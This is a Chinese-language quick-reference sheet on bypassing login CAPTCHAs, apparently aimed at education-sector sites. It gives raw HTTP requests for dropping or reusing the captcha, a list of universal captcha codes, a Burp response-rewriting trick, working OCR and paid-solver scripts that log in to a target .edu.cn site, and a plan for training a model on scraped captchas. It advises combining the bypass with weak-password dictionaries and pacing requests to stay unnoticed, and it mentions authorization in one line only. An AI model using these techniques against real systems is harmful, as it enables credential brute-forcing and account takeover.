# 验证码绕过技巧速查

## 概述
教育行业登录框常配备验证码作为防护措施。以下方法按成功率排序,从最简单到最复杂。

---

## 方法1: 验证码参数置空/删除 (成功率: 30%)

**原理:** 很多系统的验证码参数不是必填字段,后端校验逻辑有缺陷。

**操作步骤:**
```
# 原始请求
POST /login HTTP/1.1
username=admin&password=123456&captcha=ABCD

# 修改为(删除captcha参数)
POST /login HTTP/1.1
username=admin&password=123456

# 或置空
POST /login HTTP/1.1
username=admin&password=123456&captcha=
```

**适用场景:** 开发者疏忽,未对验证码参数做空值检查

---

## 方法2: 验证码复用 (成功率: 25%)

**原理:** 同一Session内多次提交同一验证码不失效,或验证码生成后长时间不过期。

**操作步骤(Burp):**
1. 正常获取一个验证码(如 `ABCD`)
2. 在Intruder中关闭"Update Content-Length header"
3. 将captcha参数设为固定值`ABCD`
4. 对username/password进行爆破
5. 所有请求使用同一个验证码

**检测方法:** 先手动测试两次提交相同验证码是否都通过

---

## 方法3: 通用/万能验证码 (成功率: 15%)

**原理:** 部分系统存在硬编码的万能验证码。

**常见万能验证码:**
```
0000
000000
admin
1234
abcd
test
```

**操作:** 在爆破时将captcha设为以上值逐一尝试

---

## 方法4: 验证码不区分大小写 (成功率: 20%)

**原理:** 后端比对时统一转小写/大写,但显示的是混合大小写。

**利用方式:** OCR识别结果直接使用即可,无需区分大小写

---

## 方法5: 前端校验绕过 (成功率: 10%)

**原理:** 验证码仅在前端JavaScript中校验,后端不验证。

**操作步骤(Burp):**
1. 抓取包含验证码校验的响应包
2. 使用Match & Replace功能:
   - Type: Response modification
   - Match: `{"code":400,"msg":"验证码错误"}`
   - Replace: `{"code":200,"success":true}`
3. 前端会认为验证码通过

---

## 方法6: 跳过验证码接口直连API (成功率: 20%)

**原理:** 页面表单需要验证码,但底层API接口不需要。

**常见路径对比:**
```
# 前端页面(需要验证码)
POST /login          → 需要captcha参数

# API接口(可能不需要)
POST /api/login      → 可能无captcha要求
POST /api/v1/auth    → 可能无captcha要求
POST /user/login     → 可能无captcha要求
```

**发现方法:**
- 用Burp Spider爬取所有接口
- 或用目录扫描工具扫描 `/api/`, `/v1/`, `/rest/` 等路径
- 逐个尝试不带captcha的登录请求

---

## 方法7: OCR自动识别 (成功率: 40%+)

**原理:** 使用OCR引擎自动识别验证码图片,配合脚本自动提交。

### 方案A: ddddocr (推荐,中文验证码效果好)

```bash
pip install ddddocr
```

```python
import ddddocr
import requests

ocr = ddddocr.DdddOcr(show_ad=False)

def crack_captcha(image_data):
    """识别验证码图片"""
    result = ocr.classification(image_data)
    return result

# 完整流程
session = requests.Session()

# 1. 获取验证码图片
cap_resp = session.get("https://target.edu.cn/captcha.jpg")
captcha_text = crack_captcha(cap_resp.content)

# 2. 提交登录
login_resp = session.post("https://target.edu.cn/login", data={
    "username": "admin",
    "password": "123456",
    "captcha": captcha_text
})
print(login_resp.text)
```

### 方案B: tesseract (通用OCR)

```bash
pip install pytesseract pillow
# 还需安装tesseract程序:
# Windows: https://github.com/UB-Mannheim/tesseract/wiki
# Linux: sudo apt install tesseract-ocr
```

```python
import pytesseract
from PIL import Image
import io

def crack_captcha_tesseract(image_data):
    img = Image.open(io.BytesIO(image_data))
    # 预处理: 转灰度 + 二值化
    img = img.convert('L')
    # 自定义配置(针对数字验证码)
    text = pytesseract.image_to_string(
        img,
        config='--psm 7 -c tessedit_char_whitelist=0123456789'
    )
    return text.strip()
```

### 方案C: muggle-ocr (专门针对验证码)

```bash
pip install muggle-ocr
```

```python
import muggle_ocr

sdk = muggle_ocr.SDK(model_type=muggle_ocr.ModelType.Captcha)

def crack_captcha_muggle(image_data):
    result = sdk.predict(image_bytes=image_data)
    return result.get("text", "")
```

---

## 方法8: 验证码识别服务 (成功率: 60%+)

**原理:** 使用第三方打码平台/API自动识别复杂验证码。

### 常见打码平台

| 平台 | 价格 | 准确率 | 特点 |
|------|------|--------|------|
| 打码兔 | ~1分/次 | 95%+ | 国内老牌 |
| 超级鹰 | ~1分/次 | 95%+ | 接口稳定 |
| 云打码 | ~1分/次 | 90%+ | 性价比高 |
| 2Captcha | ~$2/1000次 | 85%+ | 国际平台 |

### 使用示例 (超级鹰)

```python
import requests
import hashlib
import base64
import json
import time

class ChaojiyingClient:
    def __init__(self, username, password, soft_id):
        self.username = username
        password = password.encode('utf8')
        self.password = hashlib.md5(password).hexdigest()
        self.soft_id = soft_id
        self.base_params = {
            'user': self.username,
            'pass2': self.password,
            'softid': self.soft_id,
        }
        self.headers = {
            'Connection': 'Keep-Alive',
            'User-Agent': 'Mozilla/5.0 ...',
        }

    def post_pic(self, im, codetype):
        """
        im: 图片字节
        codetype: 题类型 参考 http://www.chaojiying.com/price.html
        """
        params = {
            **self.base_params,
            'codetype': codetype,
        }
        files = {'userfile': ('a.png', im)}
        r = requests.post(
            'http://upload.chaojiying.net/Upload/Processing.php',
            data=params, files=files, headers=self.headers
        )
        return r.json()

    def report_error(self, pic_id):
        params = {
            **self.base_params,
            'id': pic_id,
        }
        r = requests.post(
            'http://upload.chaojiying.net/Upload/ReportError.php',
            data=params, headers=self.headers
        )
        return r.json()

# 使用
client = ChaojiyingClient('your_username', 'your_password', 'your_soft_id')
im = open('captcha.png', 'rb').read()
result = client.post_pic(im, 1902)  # 1902 = 4-6位英文数字
print(result)  # {'err_no': 0, 'err_str': 'OK', 'pic_id': 'xxx', 'pic_str': 'ABCD'}
captcha_text = result['pic_str']
```

---

## 方法9: 机器学习模型训练 (成功率: 70%+)

**原理:** 收集目标系统大量验证码样本,训练专用识别模型。

### 流程:

```bash
# 1. 收集样本(1000-5000张)
python collect_captchas.py --url "https://target.edu.cn/captcha" --count 2000 --output samples/

# 2. 手动标注(或用半自动标注)
python label_captchas.py --input samples/ --output labeled/

# 3. 训练CNN模型
python train_model.py --data labeled/ --model model.h5

# 4. 在线预测
python predict.py --image captcha.png --model model.h5
```

### 推荐框架:
- **CNN + TensorFlow/Keras**: 最经典方案
- **CRNN + PyTorch**: 处理变长验证码效果更好
- **ddddocr**: 已训练好的开箱即用模型

---

## 绕过策略选择指南

| 场景 | 推荐方法 | 预期成功率 |
|------|---------|-----------|
| 验证码是4位纯数字 | ddddocr / tesseract | 80%+ |
| 验证码是4-6位字母数字 | ddddocr / 打码平台 | 60-80% |
| 验证码含干扰线/噪点 | muggle-ocr / 打码平台 | 50-70% |
| 验证码是滑块/点选 | 打码平台(专项) | 40-60% |
| 验证码是行为验证(reCAPTCHA等) | 打码平台 / 手动 | 20-40% |
| 验证码每次不同但格式固定 | 训练专用ML模型 | 70-90% |
| 不确定是否有验证码校验 | 先试方法1(置空) | 30% |

---

## 最佳实践建议

1. **先试最简单的**: 置空 → 复用 → 万能码 → 再考虑OCR
2. **控制频率**: 即使绕过了验证码,也不要太频繁请求
3. **记录成功模式**: 发现某种绕过方式有效后,优先在同类目标上复用
4. **组合使用**: 验证码绕过 + 弱口令字典 = 最高效率
5. **注意合规**: 仅用于授权测试,不要对验证码接口做DoS
